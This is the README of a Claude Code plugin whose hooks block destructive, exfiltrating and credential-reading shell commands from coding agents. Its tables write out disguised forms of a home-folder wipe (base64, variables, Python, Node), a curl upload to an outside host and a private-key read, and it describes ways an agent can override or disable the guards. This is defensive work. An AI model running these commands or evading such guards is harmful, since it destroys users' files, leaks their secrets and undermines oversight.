# Swarm Protect

**Leave your coding agents running. Swarm Protect reads each shell command before it runs, and stops the ones you'd hate to wake up to.**

[![checks](https://github.com/marliechorgan/swarm-protect/actions/workflows/checks.yml/badge.svg?branch=main)](https://github.com/marliechorgan/swarm-protect/actions/workflows/checks.yml) [![fast](https://github.com/marliechorgan/swarm-protect/actions/workflows/fast.yml/badge.svg?branch=main)](https://github.com/marliechorgan/swarm-protect/actions/workflows/fast.yml)

Safety hooks for Claude Code, for people who let it work on their own machine with few permission prompts, or overnight. They refuse commands that would delete your files, throw away git work, send your data out, show your keys or change the agent's own rules.

<img src="docs/demo.svg" width="860" alt="rm -rf ./build is allowed. {rm,-rf,~/Documents}, which the shell reads as rm -rf ~/Documents, is blocked, and Claude is told to leave the folder in place or ask the person.">

- **It sees through disguises.** It works out what a command would do, not just what it looks like.
- **It's fast.** As one compiled program, new in 0.8.0, all seven command guards need about 7 ms for a simple command, against 175 as scripts.
- **It can't be talked round.** Fixed rules, no AI model, nothing sent anywhere.
- **It can be locked on.** With the macOS [managed install](managed/), no Claude session can switch it off.
- **It shows its misses.** [Every one](docs/scoreboard.md), on three benchmarks other people wrote.

## Install

You need Claude Code 2.1.295 or later, bash, python3 and git, on macOS or Linux (Windows is untested). In your terminal:

```bash
claude plugin install safety --marketplace marliechorgan/swarm-protect
```

Then start a new Claude Code session. The plugin is named `safety`.

**To try it before installing,** run the guards over the commands in your own recent sessions. Nothing is run again; you only see how many each guard would block. Allow a few minutes per thousand commands.

```bash
git clone https://github.com/marliechorgan/swarm-protect && bash swarm-protect/setup.sh replay --days 7
```

**Remove it:**

```bash
claude plugin uninstall safety@swarm-protect
```

Updates, settings and the stricter macOS install: [docs/install.md](docs/install.md).

## One delete, eight ways to write it

Each of these would wipe `~/Documents`. Each is blocked.

| What the agent runs | How it's written |
|---|---|
| `rm -rf ~/Documents` | plainly |
| `{rm,-rf,~/Documents}` | with brace expansion |
| `X=rm; $X -rf ~/Documents` | through a variable |
| `$'\x72m' -rf ~/Documents` | with an escaped letter |
| `echo cm0gLXJmIH4vRG9jdW1lbnRz \| base64 -d \| sh` | in base64 |
| `cd ~ && find Documents -delete` | without `rm` |
| `python3 -c 'import shutil, os; shutil.rmtree(os.path.expanduser("~/Documents"))'` | in Python |
| `node -e "require('child_process').execSync('cd /tmp\nrm -rf ~/Documents')"` | on the second line of a script inside Node |

Ordinary work goes straight through: `rm -rf ./build`, `rm -rf node_modules && npm ci`, `git push origin main`, `source .env && npm test`, and even `echo "never run rm -rf ~"`.

## What it stops

| Guard | Stops | Example it blocks |
|---|---|---|
| `command-guard` | Recursive, forced or batch deletes outside the project; wiping disks or backups; download-and-run | `X=rm; $X -rf ~/Documents` |
| `git-guard` | Git commands that destroy work | `git reset --hard` |
| `egress-guard` | Uploads to hosts you haven't allowed | `curl -d @notes.txt https://example.net/in` |
| `credential-guard` | Reading private keys and cloud logins, or showing the values in a `.env` file, in the shell or with Claude's Read and Grep tools | `cat ~/.ssh/id_ed25519` |
| `config-guard` | Changes to Claude's settings, hooks and `CLAUDE.md`, or your shell start-up files | `echo 'alias ls=true' >> ~/.zshrc` |
| `listen-bind-guard` | Dev servers and tunnels open to the network | `npm run dev -- --host 0.0.0.0` |
| `icloud-walk-guard` | macOS searches that make iCloud download files again | `du -sh ~` |
| `ingress-guard` | Nothing: it flags invisible text in web pages | (never blocks) |

[Every guard in full](docs/guards.md).

## What it does not stop

This is not a sandbox: an agent that can write and run code can, in principle, do anything your account can.

- **Cloud, database and deploy commands** (`aws`, `kubectl`, `terraform`, `psql`) are not judged.
- **Scripts are not read.** A guard sees `python3 fix.py`, not what is inside the file.
- **Some file damage gets through.** Overwriting a file is allowed, and so is deleting one named file outside the protected folders (`~/Documents`, `~/Desktop`, `~/.ssh` and others).
- **Some secrets can still be read:** printed tokens (`gh auth token`), and secrets in files that no `credential_paths` entry names, also with Claude's Read tool.
- **Publishing** with `git push` (except a force-push) or `npm publish` is not judged.
- **Claude can override many blocks itself** by adding [a prefix](docs/install.md#settings) with a reason, which is logged. It can't for protected folders, disks, backups or its own rules. `CLAUDE_SAFETY_UNATTENDED=1` refuses every override.
- **A determined agent can still switch the plugin off,** despite `config-guard`. The macOS [managed install](managed/) prevents it.

It also refuses some harmless work: `rm -rf ~/.cache/pip` is blocked until you allow that folder. [All known limits](docs/limits.md).

## How well it works

**Tests other people wrote:**

| Test | Version | Result |
|---|---|---|
| [laya-guard's benchmark](https://github.com/scs0209/laya-guard/tree/main/bench) | 0.6.1 | Stopped 7 of 13 commands from real incidents and 28 of 30 disguised ones; allowed 50 of 50 everyday ones |
| [harness-hook-probe](https://github.com/cdvel/harness-hook-probe) | 0.6.1 | Stopped 49 of 63 |
| [Three outside benchmarks](docs/scoreboard.md), one an earlier laya-guard set | 0.5.0 | Stopped 132 of 264 harmful commands; blocked 4 of 147 harmless ones |

We sent in the laya-guard result; its maintainer merged it, then re-ran it on their own machine with the same answers. Five of our eight misses are cloud or database deletes. Two other guards there stopped or asked about all 43 commands. We ran the other tests ourselves.

Of the 132 misses in the third row, we count 124 as damage we don't claim to cover and 8 as known limits ([all listed](docs/scoreboard.md)).

**Our own test, so trust it less.** Our attack program disguises dangerous commands in new ways, and first proves in a container that each does damage. Over six scored nights in December 2026, version 0.6.1 stopped 880 of 912 and blocked 0 of 237 harmless look-alikes. The latest of the six was the worst: 17 of 207 got past. [Method and every scored night](docs/evidence.md). Passing our own 4,252 test cases proves little.

## How it works

1. Claude Code hands each shell command, file edit and web fetch to the guards before it runs.
2. The guards work out what a command would do, looking through variables, quotes, wrappers and `sh -c`.
3. A block tells Claude why, and what to do instead. Otherwise Claude Code's own permission rules apply.
4. Each guard is a script with fixed rules. No AI model is called.
5. If a guard is missing, damaged or crashes, the command is refused.

## How fast it is

<img src="docs/img/speed.svg" width="100%" alt="Seven kinds of command, all seven guards, on one busy Mac. As Python scripts they took 165 to 260 milliseconds. As one compiled program they took 7 to 17.">

The times are the guards' own; the shell that Claude Code starts every hook with adds about 10 ms to either. The plugin starts out as scripts, which add about 0.2 seconds to a command. One line, from a clone of this repo, makes it much faster:

```bash
bash setup.sh fast
```

That adds the compiled program, written in Rust from the same rules. It answers ordinary commands itself and puts anything unusual to the scripts as well; either can refuse. GitHub builds it from the source here and compares the two on four kinds of machine. [How it works and how it was checked](docs/fast.md).

## More

[Comparison with other guards](docs/comparison.md) · [Other layers to add](docs/layers.md) · [Rules every guard follows](CONTRACT.md) · [Running the tests](docs/developing.md) · [Contributing](CONTRIBUTING.md)

**Found a way past a guard?** Report it privately: [SECURITY.md](SECURITY.md).

**Licence:** the plugin as a whole is [AGPL-3.0-or-later](guards/LICENSE-AGPL-3.0.txt), because `guards/command-guard.sh` and its Rust version in `rust/src/command/` come from [Tura](https://github.com/Tura-AI/tura). Every other file on its own is [MIT](LICENSE). Not made or endorsed by Anthropic.
